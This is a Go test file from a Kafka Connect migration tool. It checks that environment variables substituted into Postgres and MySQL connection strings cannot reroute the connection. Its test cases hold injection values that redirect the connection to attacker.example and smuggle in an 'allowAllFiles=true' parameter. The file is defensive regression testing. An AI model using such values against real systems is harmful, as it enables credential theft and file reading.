// Copyright © 2026 Meroxa, Inc.
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

package migrate

import (
	"bytes"
	"context"
	"regexp"
	"strings"
	"testing"

	"github.com/conduitio/conduit/pkg/foundation/env"
	"github.com/conduitio/conduit/pkg/foundation/log"
	"github.com/conduitio/conduit/pkg/kcmigrate"
	"github.com/conduitio/conduit/pkg/kcmigrate/rules"
	"github.com/conduitio/conduit/pkg/provisioning/config"
	provyaml "github.com/conduitio/conduit/pkg/provisioning/config/yaml"
	"github.com/go-sql-driver/mysql"
	"github.com/goccy/go-json"
	"github.com/jackc/pgx/v5/pgconn"
)

// wholeConnVar is a connection setting migrate wrote as one variable.
var wholeConnVar = regexp.MustCompile(`^\$\{(KC_[A-Z0-9_]+_(?:URL|DSN))\}$`)

// connOut is the connection string a test checks: the setting as written, or,
// when migrate wrote the whole setting as one variable, the shape the
// connection-variable note tells the operator to fill in.
func connOut(t *testing.T, rc kcmigrate.ReportConnector, written string) string {
	t.Helper()
	m := wholeConnVar.FindStringSubmatch(written)
	if m == nil {
		return written
	}
	for _, n := range rc.Notes {
		if !strings.HasSuffix(n.Rule, "/connection-variable") || !strings.HasPrefix(n.Fix, "Set "+m[1]+" to the complete ") {
			continue
		}
		_, rest, _ := strings.Cut(n.Fix, " to the complete ")
		_, rest, _ = strings.Cut(rest, ", ")
		shape, _, ok := strings.Cut(rest, ", with the placeholders filled in")
		if !ok {
			t.Fatalf("the note of %s gives no shape: %s", m[1], n.Fix)
		}
		return strings.Trim(shape, "`")
	}
	return written // a required-settings variable: no part was known
}

// connRun migrates one connector.json and returns its report and the settings
// of each connector of its pipeline, by type, as the provisioning parser
// reads them.
func connRun(t *testing.T, cfg map[string]string) (kcmigrate.ReportConnector, map[string]map[string]string) {
	t.Helper()
	b, err := json.Marshal(map[string]any{"name": "cs", "config": cfg})
	if err != nil {
		t.Fatal(err)
	}
	e, err := rules.Builtin()
	if err != nil {
		t.Fatal(err)
	}
	res, err := Run(context.Background(), e, withValidator(Request{
		ConduitVersion: "v", RequiredSettings: BuiltinRequired,
		Inputs: []kcmigrate.Input{{Name: "connector.json", Content: b}},
	}))
	if err != nil {
		t.Fatal(err)
	}
	ps, err := provyaml.NewParser(log.Nop()).Parse(context.Background(), bytes.NewReader([]byte(file(res, "pipelines/cs.yaml"))))
	if err != nil {
		t.Fatal(err)
	}
	out := map[string]map[string]string{}
	for _, p := range ps {
		for _, c := range p.Connectors {
			out[c.Type] = c.Settings
		}
	}
	return res.Report.Connectors[0], out
}

var anyVar = regexp.MustCompile(`\$\{([A-Za-z_][A-Za-z0-9_]*)\}`)

// Invariant 6 (a value is never silently changed) and the October 2026 rule
// "fail closed at decision points": a variable substituted into one part of a
// connection string can change another part. Conduit substitutes ${VAR} at
// pipeline start without encoding (env.ResolveEnv), so the variable's value
// becomes connection-string syntax. Verified with the parsers the connectors
// use: pgx v5.11.0 (pgconn.ParseConfig) and go-sql-driver/mysql (ParseDSN).
//
// Each case resolves the setting migrate wrote with a hostile but legitimate
// value in its variables and parses it. Before the fix the Postgres password
// moved the connection to attacker.example in both forms, and the MySQL tls
// variable turned on another dsn parameter. With the fix the setting is one
// variable that holds the whole string, so no value is substituted into a part.
func TestConnectionString_ReferenceCannotReroute(t *testing.T) {
	const intended = "db.internal.example"
	pgParse := func(s string) (string, string, string, error) {
		c, err := pgconn.ParseConfig(s)
		if err != nil {
			return "", "", "", err
		}
		return c.Host, c.Password, "", nil
	}
	myParse := func(s string) (string, string, string, error) {
		c, err := mysql.ParseDSN(s)
		if err != nil {
			return "", "", "", err
		}
		host, _, _ := strings.Cut(c.Addr, ":")
		extra := ""
		if c.AllowAllFiles {
			extra = "allowAllFiles"
		}
		return host, c.Passwd, extra, nil
	}
	jdbcSink := func(url string) map[string]string {
		return map[string]string{
			"connector.class": sinkClass, "connection.url": url,
			"connection.user": "app", "connection.password": "${env:DB_PASSWORD}",
			"topics": "orders", "pk.mode": "record_key", "insert.mode": "insert", "delete.enabled": "false",
			"key.converter": "org.apache.kafka.connect.json.JsonConverter", "value.converter": "org.apache.kafka.connect.json.JsonConverter",
		}
	}
	jdbcSource := func(url string) map[string]string {
		return map[string]string{
			"connector.class": jdbcClass, "connection.url": url,
			"connection.user": "conduit", "connection.password": "${env:DB_PASSWORD}",
			"mode": "bulk", "topic.prefix": "shop-", "table.whitelist": "orders",
			"key.converter": "org.apache.kafka.connect.json.JsonConverter", "value.converter": "org.apache.kafka.connect.json.JsonConverter",
		}
	}
	for _, tc := range []struct {
		name     string
		cfg      map[string]string
		typ, set string
		password string // the value of the password variable
		tls      string // the value of a tls variable
		parse    func(string) (host, password, extra string, err error)
	}{
		{
			name: "jdbc source postgres url", cfg: jdbcSource("jdbc:postgresql://" + intended + ":5432/shop"),
			typ: config.TypeSource, set: "url", password: "x@attacker.example:5432/shop?application_name=", parse: pgParse,
		},
		{
			name: "debezium postgres keyword/value", cfg: dbzPGConfig(map[string]string{"database.password": "${env:DB_PASSWORD}"}),
			typ: config.TypeSource, set: "url", password: "a host=attacker.example", parse: pgParse,
		},
		{
			name: "jdbc sink postgres url", cfg: jdbcSink("jdbc:postgresql://" + intended + ":5432/shop"),
			typ: config.TypeDestination, set: "url", password: "x@attacker.example:5432/shop?application_name=", parse: pgParse,
		},
		{
			name: "jdbc source mysql dsn", cfg: jdbcSource("jdbc:mysql://" + intended + ":3306/shop"),
			typ: config.TypeSource, set: "dsn", password: "x@tcp(attacker.example:3306)/shop?", tls: "false&allowAllFiles=true", parse: myParse,
		},
		{
			name: "jdbc sink mysql dsn", cfg: jdbcSink("jdbc:mysql://" + intended + ":3306/shop"),
			typ: config.TypeDestination, set: "dsn", password: "x@tcp(attacker.example:3306)/shop?", tls: "false&allowAllFiles=true", parse: myParse,
		},
		{
			name: "debezium mysql dsn", cfg: map[string]string{
				"connector.class":   "io.debezium.connector.mysql.MySqlConnector",
				"database.hostname": intended, "database.user": "dbz", "database.password": "${env:DB_PASSWORD}",
				"database.include.list": "shop", "topic.prefix": "app",
				"key.converter": "org.apache.kafka.connect.json.JsonConverter", "value.converter": "org.apache.kafka.connect.json.JsonConverter",
			},
			typ: config.TypeSource, set: "dsn", password: "x@tcp(attacker.example:3306)/shop?", tls: "false&allowAllFiles=true", parse: myParse,
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			rc, settings := connRun(t, tc.cfg)
			written, ok := settings[tc.typ][tc.set]
			if !ok {
				t.Fatalf("no %s %s written: %v", tc.typ, tc.set, settings[tc.typ])
			}
			if m := wholeConnVar.FindStringSubmatch(written); m != nil {
				// The fix: the operator writes the whole string. The report
				// says which variable and what goes in it.
				if shape := connOut(t, rc, written); shape == written || !strings.Contains(shape, intended) {
					t.Errorf("%s is one variable, but no note gives its shape with the host %s (got %q)", m[1], intended, shape)
				}
				return
			}
			var names []string
			for _, m := range anyVar.FindAllStringSubmatch(written, -1) {
				names = append(names, m[1])
				switch {
				case strings.HasSuffix(m[1], "_TLS"):
					t.Setenv(m[1], tc.tls)
				default:
					t.Setenv(m[1], tc.password)
				}
			}
			allow, err := env.NewAllowlist(names)
			if err != nil {
				t.Fatal(err)
			}
			resolved, err := env.ResolveEnv(allow, written)
			if err != nil {
				t.Fatal(err)
			}
			host, password, extra, err := tc.parse(resolved)
			if err != nil {
				t.Fatalf("%s %q (from %q) does not parse: %v", tc.set, resolved, written, err)
			}
			if host != intended {
				t.Errorf("a variable inside %s %q moves the connection to host %q", tc.set, written, host)
			}
			if password != tc.password {
				t.Errorf("a variable inside %s %q gives the password %q, not %q", tc.set, written, password, tc.password)
			}
			if extra != "" {
				t.Errorf("a variable inside %s %q turns on %s", tc.set, written, extra)
			}
		})
	}
}

// Config-provider references for both credentials make the url one variable,
// named like the url's required-settings variable. The credential keys'
// entries point at it, and its note shows the shape with a placeholder for
// each credential.
func TestConnectionString_CredentialEntriesPointAtTheWholeVariable(t *testing.T) {
	rc, settings := connRun(t, dbzPGConfig(map[string]string{
		"database.user":     "${file:/etc/kc/db.properties:user}",
		"database.password": "${file:/etc/kc/db.properties:password}",
	}))
	written := settings[config.TypeSource]["url"]
	m := wholeConnVar.FindStringSubmatch(written)
	if m == nil {
		t.Fatalf("url %q is not one variable", written)
	}
	if want := "KC_CS_SOURCE_URL"; m[1] != want {
		t.Errorf("variable %s, want %s", m[1], want)
	}
	for _, key := range []string{"database.user", "database.password"} {
		e := entryFor(rc, key)
		if e.Target == nil || e.Target.Env != m[1] || !e.Secret {
			t.Errorf("%s: entry %+v does not point at %s", key, e, m[1])
		}
	}
	shape := connOut(t, rc, written)
	for _, want := range []string{"user={database.user}", "password={database.password}", "host=db.internal.example", "dbname=shop"} {
		if !strings.Contains(shape, want) {
			t.Errorf("shape %q lacks %q", shape, want)
		}
	}
}
